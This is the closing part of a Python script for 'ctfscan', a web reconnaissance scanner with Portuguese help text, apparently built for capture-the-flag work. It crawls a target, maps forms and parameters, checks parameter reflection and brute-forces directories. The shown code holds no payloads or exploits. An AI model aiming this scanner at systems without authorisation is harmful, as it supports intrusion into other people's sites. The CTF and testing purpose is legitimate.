    ap.add_argument("--no-reflect", action="store_true", help="nao testa reflexao de parametros")
    ap.add_argument("--no-crawl", action="store_true", help="nao faz spider (so a URL dada)")
    ap.add_argument("--full", action="store_true", help="modo completo: depth 3, mais paginas")
    ap.add_argument("--insecure", "-k", action="store_true", help="ignora erro de certificado TLS (CTF)")
    ap.add_argument("-H", "--header", action="append", help="header extra 'Nome: valor' (repetivel)")
    ap.add_argument("--cookie", help="cookie(s) p/ requests autenticados")
    ap.add_argument("-A", "--user-agent", help="User-Agent custom")
    ap.add_argument("--proxy", help="proxy (ex: http://127.0.0.1:8080 p/ Burp)")
    ap.add_argument("-v", "--verbose", action="store_true", help="saida verbosa")
    ap.add_argument("--no-color", action="store_true", help="desliga cores")
    ap.add_argument("--version", action="version", version="ctfscan " + VERSION)
    args = ap.parse_args()

    C.setup(force=False)
    if args.no_color:
        C.enabled = False

    if not re.match(r"^https?://", args.target):
        args.target = "http://" + args.target

    banner()

    depth = args.depth
    max_pages = args.max_pages
    if args.full:
        depth = max(depth, 3)
        max_pages = max(max_pages, 400)

    wl = None
    if args.wordlist:
        try:
            wl = load_wordlist(args.wordlist)
            print(dim("[.] Wordlist carregada: %d entradas" % len(wl)))
        except Exception as e:
            print(red("[!] Erro lendo wordlist: %s" % e))
            sys.exit(1)

    http = HttpClient(
        timeout=args.timeout, insecure=args.insecure,
        headers=parse_headers(args.header), cookie=args.cookie,
        user_agent=args.user_agent, proxy=args.proxy, delay=args.delay,
    )

    # confere se o alvo responde
    probe = http.request(args.target)
    if probe.error:
        print(red("[!] Nao consegui acessar o alvo: %s" % probe.error))
        print(dim("    Dica: cheque host/porta, use --insecure p/ TLS self-signed, ou --proxy."))
        sys.exit(1)
    print(green("[+] Alvo respondeu: HTTP %s (%d bytes)" % (probe.status, probe.length)))

    sc = Scanner(
        args.target, http, max_depth=depth, max_pages=max_pages,
        threads=args.threads, wordlist=wl,
        do_dirs=not args.no_dirs, do_reflect=not args.no_reflect,
        verbose=args.verbose,
    )

    try:
        if args.no_crawl:
            sc.visited.add(args.target)
            sc._record_url_params(args.target, "GET")
            sc._fingerprint(probe)
            parser = PageParser()
            parser.feed(probe.text)
            for f in parser.forms:
                action = sc.norm(f["action"] or args.target, args.target)
                sc.forms_found.append({"url": args.target, "action": action,
                                       "method": f["method"], "inputs": f["inputs"]})
                base = action.split("?")[0]
                for inp in f["inputs"]:
                    if inp["name"]:
                        sc.params[base].add(inp["name"])
                        sc.param_methods[(base, inp["name"])] = f["method"]
            for cm in parser.comments:
                sc.comments.append((args.target, cm))
        else:
            sc.crawl()
        sc.classify()
        sc.dirbrute()
        sc.report(json_path=args.output)
    except KeyboardInterrupt:
        print(yellow("\n[!] Interrompido. Gerando relatorio parcial..."))
        sc.report(json_path=args.output)
        sys.exit(130)


if __name__ == "__main__":
    main()
